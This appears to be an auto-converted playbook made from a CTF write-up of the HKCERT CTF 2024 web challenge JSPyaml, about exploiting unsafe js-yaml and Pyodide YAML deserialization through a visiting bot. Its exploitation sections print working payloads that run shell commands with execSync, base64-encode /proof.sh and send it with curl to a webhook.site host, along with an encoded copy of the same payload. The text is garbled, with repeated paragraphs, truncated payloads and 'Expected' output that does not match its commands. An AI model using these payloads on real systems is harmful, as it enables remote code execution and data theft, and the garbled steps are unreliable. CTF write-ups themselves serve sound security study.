---
id: challenge-jspyaml-e71ee1
name: JSPyaml
description: Solved by: @siunam 18 solves / 400 points Author: @Ozetta Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆
category: web
triggers: [jspyaml, command_injection, hkcert ctf 2024]
tools: [curl, python, strings, file, docker]
artifacts: [.log, .zip, .json, .yml]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-887c451ea7c2
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# JSPyaml

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-887c451ea7c2.json` (`TECH-9BCC9915847EC54A`)
**Source validation:** `imported`

## When to use

- JSPyaml
- command_injection
- HKCERT CTF 2024

## Steps

### 1. Enumeration

Index page: In here, we can submit a YAML data. Let's try it! Hmm... There's not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reading the source code, we have the following findings: 1. This web application is written in JavaScript with framework "Express.js" 2. This challenge has a "bot" that can visit any URL that we provided, which indicates that this challenge involves with client-side vulnerabilities. Let's dive into

```bash
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml)-[2024.11.17|17:01:52(HKT)]
└> file jspyaml_3c3a6ee9d56cc287a5852cc8873b594b.zip
jspyaml_3c3a6ee9d56cc287a5852cc8873b594b.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml)-[2024.11.17|17:01:54(HKT)]
└> unzip jspyaml_3c3a6ee9d56cc287a5852cc8873b594b.zip
Archive:  jspyaml_3c3a6ee9d56cc287a5852cc8873b594b.zip
   creating: web/
  inflating: web/proof.sh
  inflating: web/package.json
  inflating: web/Dockerfile
  inflating: web/server.js
  inflating: web/bot.js
  inflating: docker-compose.yml
```

**Expected:** [...] COPY proof.sh /proof.sh ... const express = require('express'); [...] const cookieParser = require('cookie-parser'); [...] const {URLSearchParams} = require('url'); const ip = require('ip'); [...] const app = express(); app.use(cookieParser()); app.use(express.urlencoded({extended:false})); [...] app.post('/debug', (req, res) => { if(ip.isLoopback(req.ip) && req.cookies.debug === 'on'){ const yaml = require('js-yaml'); let schema = yaml.DEFAULT_SCHEMA.extend(require('js-yaml-js-types').all

### 2. Enumeration (command 2)

Index page: In here, we can submit a YAML data. Let's try it! Hmm... There's not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reading the source code, we have the following findings: 1. This web application is written in JavaScript with framework "Express.js" 2. This challenge has a "bot" that can visit any URL that we provided, which indicates that this challenge involves with client-side vulnerabilities. Let's dive into

```bash
#!/bin/sh
echo <REDACTED_FLAG>
```

**Expected:** [...] COPY proof.sh /proof.sh ... const express = require('express'); [...] const cookieParser = require('cookie-parser'); [...] const {URLSearchParams} = require('url'); const ip = require('ip'); [...] const app = express(); app.use(cookieParser()); app.use(express.urlencoded({extended:false})); [...] app.post('/debug', (req, res) => { if(ip.isLoopback(req.ip) && req.cookies.debug === 'on'){ const yaml = require('js-yaml'); let schema = yaml.DEFAULT_SCHEMA.extend(require('js-yaml-js-types').all

### 3. Enumeration (command 3)

Index page: In here, we can submit a YAML data. Let's try it! Hmm... There's not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reading the source code, we have the following findings: 1. This web application is written in JavaScript with framework "Express.js" 2. This challenge has a "bot" that can visit any URL that we provided, which indicates that this challenge involves with client-side vulnerabilities. Let's dive into

```bash
const yaml = require('js-yaml');
const unsafe = require('js-yaml-js-types').all;

const schema = yaml.DEFAULT_SCHEMA.extend(unsafe);

const src = `
- !!js/regexp /pattern/gim
- !!js/undefined ''
- !!js/function 'function () { return true }'
`

yaml.load(src, { schema });
```

**Expected:** [...] COPY proof.sh /proof.sh ... const express = require('express'); [...] const cookieParser = require('cookie-parser'); [...] const {URLSearchParams} = require('url'); const ip = require('ip'); [...] const app = express(); app.use(cookieParser()); app.use(express.urlencoded({extended:false})); [...] app.post('/debug', (req, res) => { if(ip.isLoopback(req.ip) && req.cookies.debug === 'on'){ const yaml = require('js-yaml'); let schema = yaml.DEFAULT_SCHEMA.extend(require('js-yaml-js-types').all

### 4. Exploitation

Armed with above information, the exploitation steps are: 1. Prepare our client-side YAML deserialization payload, which sets the bot's cookie and send a POST request to the debug route 2. Send URL http://localhost:3000/# to the bot 3. The bot visits our URL, executes our client-side YAML deserialization payload 4. The bot sends our server-side YAML deserialization payload to the debug route 5. The server-side payload exfiltrate the flag via OOB (Out-of-Band) data exfiltration. (Because we can't

```bash
app.post('/report', async (req, res) => {
    const url = req.body.url;
    browse(url);
});
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml)-[2024.11.17|20:12:44(HKT)] └> docker compose up [...] [+] Running 2/2 ✔ Network jspyaml_default Created 0.1s ✔ Container jspyaml-jspyaml-1 Created 0.0s Attaching to jspyaml-1 jspyaml-1 | Server is running at http://localhost:3000 ... InRvU3RyaW5nIjogITx0YWc6eWFtbC5vcmcsMjAwMjpqcy9mdW5jdGlvbj4gImZ1bmN0aW9uICgpe2NvbnNvbGUubG9nKHByb2Nlc3MubWFpbk1vZHVsZS5yZXF1aXJlKCdjaGlsZF9wcm9jZXNzJykuZXhlY1N5bmMoJ2NhdCAvcHJvb2Yuc2ggfCBiYXNlNjQgLXcwIHwgY3VybCAt

### 5. Exploitation (command 2)

Armed with above information, the exploitation steps are: 1. Prepare our client-side YAML deserialization payload, which sets the bot's cookie and send a POST request to the debug route 2. Send URL http://localhost:3000/# to the bot 3. The bot visits our URL, executes our client-side YAML deserialization payload 4. The bot sends our server-side YAML deserialization payload to the debug route 5. The server-side payload exfiltrate the flag via OOB (Out-of-Band) data exfiltration. (Because we can't Documented artifact: "toString": ! "function (){console.log(process.mainModule.require('child_process').execSync('cat /proof.sh | base64 -w0 | curl -d @- https://webhook.site/1ded601d-f3f1-40eb-a99c-ab9746346425').toString())}"

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml)-[2024.11.17|20:12:44(HKT)] └> docker compose up [...] [+] Running 2/2 ✔ Network jspyaml_default Created 0.1s ✔ Container jspyaml-jspyaml-1 Created 0.0s Attaching to jspyaml-1 jspyaml-1 | Server is running at http://localhost:3000 ... InRvU3RyaW5nIjogITx0YWc6eWFtbC5vcmcsMjAwMjpqcy9mdW5jdGlvbj4gImZ1bmN0aW9uICgpe2NvbnNvbGUubG9nKHByb2Nlc3MubWFpbk1vZHVsZS5yZXF1aXJlKCdjaGlsZF9wcm9jZXNzJykuZXhlY1N5bmMoJ2NhdCAvcHJvb2Yuc2ggfCBiYXNlNjQgLXcwIHwgY3VybCAt

### 6. Exploitation (command 3)

Armed with above information, the exploitation steps are: 1. Prepare our client-side YAML deserialization payload, which sets the bot's cookie and send a POST request to the debug route 2. Send URL http://localhost:3000/# to the bot 3. The bot visits our URL, executes our client-side YAML deserialization payload 4. The bot sends our server-side YAML deserialization payload to the debug route 5. The server-side payload exfiltrate the flag via OOB (Out-of-Band) data exfiltration. (Because we can't Documented artifact: !!python/object/new:type args: ["z", !!python/tuple [], {"extend": !!python/name:exec }] listitems: "print(__import__('pyodide').code.run_js('document.cookie=`debug=on`;const data=new URLSearchParams();data.append(`yaml`, `\"toString\": ! \"function (){console.log(process.mainModule.require(\'child_process\').execSync(\'cat /proof.sh | base64 -w0 | curl -d @- https://webhook.site/1ded601d-f3f1-40eb-a99c-ab9746346425\').toString())}\"`);fetch(`//localhost:3000/debug`,{method

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml)-[2024.11.17|20:12:44(HKT)] └> docker compose up [...] [+] Running 2/2 ✔ Network jspyaml_default Created 0.1s ✔ Container jspyaml-jspyaml-1 Created 0.0s Attaching to jspyaml-1 jspyaml-1 | Server is running at http://localhost:3000 ... InRvU3RyaW5nIjogITx0YWc6eWFtbC5vcmcsMjAwMjpqcy9mdW5jdGlvbj4gImZ1bmN0aW9uICgpe2NvbnNvbGUubG9nKHByb2Nlc3MubWFpbk1vZHVsZS5yZXF1aXJlKCdjaGlsZF9wcm9jZXNzJykuZXhlY1N5bmMoJ2NhdCAvcHJvb2Yuc2ggfCBiYXNlNjQgLXcwIHwgY3VybCAt

## Placeholders to review

`HKCERT`, `HKT`, `REDACTED_FLAG`, `DEFAULT_SCHEMA`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
